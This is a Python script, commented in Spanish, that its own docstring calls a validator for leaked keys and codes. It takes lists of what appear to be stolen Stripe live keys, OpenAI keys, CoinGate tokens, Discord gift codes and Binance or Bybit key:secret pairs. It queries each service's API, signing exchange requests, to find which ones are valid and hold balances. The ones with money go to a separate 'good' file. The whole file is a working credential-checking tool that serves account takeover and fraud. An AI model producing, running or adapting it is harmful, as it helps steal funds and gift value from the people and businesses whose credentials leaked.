#!/usr/bin/env python3
"""Valida claves y codigos filtrados. Solo lectura, sin captcha.

Uso: python3 /app/validador_claves.py entradas.txt [--tipo auto|stripe|discord|coingate|openai|binance|bybit] [--pausa 0.4]
Entrada: una por linea. Para exchange, clave:secreto
"""
import hashlib
import hmac
import json
import os
import re
import sys
import time
from datetime import datetime, timezone

import transporte

SALIDA = "/data/claves-resultados.jsonl"
BUENAS = "/data/claves-buenas.txt"

STRIPE = re.compile(r"(?:sk|rk)_live_[A-Za-z0-9]{16,}")
OPENAI = re.compile(r"sk-(?:proj-)?[A-Za-z0-9_-]{20,}")
GIFT = re.compile(r"discord(?:app)?\.com/gifts/([A-Za-z0-9]{16,24})")
SUELTO = re.compile(r"[A-Za-z0-9]{16,24}")


def arg(nombre, defecto=None):
    if nombre in sys.argv:
        try:
            return sys.argv[sys.argv.index(nombre) + 1]
        except IndexError:
            pass
    return defecto


def anotar(r):
    with open(SALIDA, "a", encoding="utf-8") as f:
        f.write(json.dumps(r, ensure_ascii=False) + "\n")
        f.flush()
        os.fsync(f.fileno())
    if r["estado"] == "con_dinero":
        with open(BUENAS, "a", encoding="utf-8") as f:
            f.write("%s\t%s\t%s\n" % (r["entrada"], r["tipo"], r.get("detalle") or ""))
            f.flush()
            os.fsync(f.fileno())


def stripe(clave):
    r = transporte.pedir("https://api.stripe.com/v1/balance",
                          cabeceras={"Authorization": "Bearer " + clave}, plazo=20)
    if r.codigo == 0:
        return "error_red", r.error[:120]
    if r.codigo == 401:
        return "invalida", None
    if r.codigo != 200:
        return "error_%s" % r.codigo, None
    j = r.json() or {}
    saldos = []
    for c in (j.get("available") or []):
        if c.get("amount"):
            saldos.append("%.2f %s" % (c["amount"] / 100.0, (c.get("currency") or "").upper()))
    return ("con_dinero" if saldos else "valida_sin_dinero"), ", ".join(saldos) or None


def coingate(clave):
    r = transporte.pedir("https://api.coingate.com/v2/auth/test",
                          cabeceras={"Authorization": "Token " + clave}, plazo=20)
    if r.codigo == 0:
        return "error_red", r.error[:120]
    if r.codigo == 200:
        return "valida_sin_dinero", None
    if r.codigo in (401, 403):
        return "invalida", None
    return "error_%s" % r.codigo, None


def discord(entrada):
    m = GIFT.search(entrada)
    codigo = m.group(1) if m else entrada.rstrip("/").split("/")[-1]
    url = ("https://discord.com/api/v9/entitlements/gift-codes/%s"
           "?with_application=false&with_subscription_plan=true" % codigo)
    r = transporte.pedir(url, cabeceras={"Accept": "application/json"}, plazo=20)
    if r.codigo == 0:
        return "error_red", r.error[:120]
    if r.codigo == 200:
        j = r.json() or {}
        plan = ((j.get("subscription_plan") or {}).get("name")
                or (j.get("sku") or {}).get("name") or "regalo")
        maximo = j.get("max_uses") or 1
        usado = "usado" if (j.get("uses") or 0) >= maximo else "sin_usar"
        return "con_dinero", "%s (%s)" % (plan, usado)
    if r.codigo == 404:
        return "invalida", None
    if r.codigo == 429:
        return "limite", None
    return "error_%s" % r.codigo, None


def openai(clave):
    r = transporte.pedir("https://api.openai.com/v1/models",
                          cabeceras={"Authorization": "Bearer " + clave}, plazo=20)
    if r.codigo == 0:
        return "error_red", r.error[:120]
    if r.codigo == 200:
        return "valida_sin_dinero", None
    if r.codigo == 401:
        return "invalida", None
    return "error_%s" % r.codigo, None


def binance(par):
    clave, _, secreto = par.partition(":")
    if not secreto:
        return "sin_secreto", None
    q = "recvWindow=5000&timestamp=%d" % int(time.time() * 1000)
    firma = hmac.new(secreto.encode(), q.encode(), hashlib.sha256).hexdigest()
    r = transporte.pedir("https://api.binance.com/api/v3/account?" + q + "&signature=" + firma,
                          cabeceras={"X-MBX-APIKEY": clave}, plazo=20)
    if r.codigo == 0:
        return "error_red", r.error[:120]
    if r.codigo == 200:
        j = r.json() or {}
        saldos = ["%s %s" % (b.get("free"), b.get("asset"))
                  for b in (j.get("balances") or []) if float(b.get("free") or 0) > 0]
        return ("con_dinero" if saldos else "valida_sin_dinero"), ", ".join(saldos[:8]) or None
    if r.codigo in (400, 401):
        return "invalida", None
    if r.codigo == 429:
        return "limite", None
    return "error_%s" % r.codigo, None


def bybit(par):
    clave, _, secreto = par.partition(":")
    if not secreto:
        return "sin_secreto", None
    ts = str(int(time.time() * 1000))
    firma = hmac.new(secreto.encode(), (ts + clave + "5000").encode(), hashlib.sha256).hexdigest()
    r = transporte.pedir("https://api.bybit.com/v5/account/wallet-balance?accountType=UNIFIED",
                          cabeceras={"X-BAPI-API-KEY": clave, "X-BAPI-TIMESTAMP": ts,
                                     "X-BAPI-SIGN": firma, "X-BAPI-RECV-WINDOW": "5000"}, plazo=20)
    if r.codigo == 0:
        return "error_red", r.error[:120]
    if r.codigo == 200:
        j = r.json() or {}
        if j.get("retCode") == 0:
            return "valida_sin_dinero", None
        return "invalida", str(j.get("retMsg"))[:80]
    if r.codigo == 429:
        return "limite", None
    return "error_%s" % r.codigo, None


MAPA = {"stripe": stripe, "coingate": coingate, "discord": discord,
        "openai": openai, "binance": binance, "bybit": bybit}


def adivinar(entrada):
    if GIFT.search(entrada):
        return "discord"
    if STRIPE.search(entrada):
        return "stripe"
    if OPENAI.search(entrada):
        return "openai"
    if ":" in entrada:
        return "binance"
    if SUELTO.fullmatch(entrada):
        return "discord"
    return "coingate"


def main():
    if len(sys.argv) < 2:
        raise SystemExit("uso: validador_claves.py entradas.txt [--tipo ...]")
    tipo = arg("--tipo", "auto") or "auto"
    pausa = float(arg("--pausa", "0.4"))

    with open(sys.argv[1], encoding="utf-8") as f:
        lineas = [l.strip() for l in f if l.strip()]

    hechas = set()
    if os.path.isfile(SALIDA):
        with open(SALIDA, encoding="utf-8") as f:
            for l in f:
                try:
                    hechas.add(json.loads(l)["entrada"])
                except Exception:
                    pass

    pendientes = [l for l in lineas if l not in hechas]
    print("%d pendientes de %d" % (len(pendientes), len(lineas)), flush=True)

    for entrada in pendientes:
        t = tipo if tipo != "auto" else adivinar(entrada)
        fn = MAPA.get(t)
        if not fn:
            print("%-24s tipo desconocido" % entrada[:24], flush=True)
            continue
        try:
            estado, detalle = fn(entrada)
        except Exception as e:
            estado, detalle = "error_red", str(e)[:80]
        anotar({"entrada": entrada, "tipo": t, "estado": estado, "detalle": detalle,
                "ts": datetime.now(timezone.utc).isoformat()})
        print("%-24s %-10s %-18s %s" % (entrada[:24], t, estado, detalle or ""), flush=True)
        if estado == "limite":
            time.sleep(5)
        time.sleep(pausa)


if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "--probar":
        _r = transporte.pedir("https://api.stripe.com/v1/balance",
                              cabeceras={"Authorization": "Bearer sk_live_x"}, plazo=15)
        print("codigo", _r.codigo, "estado", _r.estado, "imp", _r.impersonate, "error", _r.error)
    else:
        main()
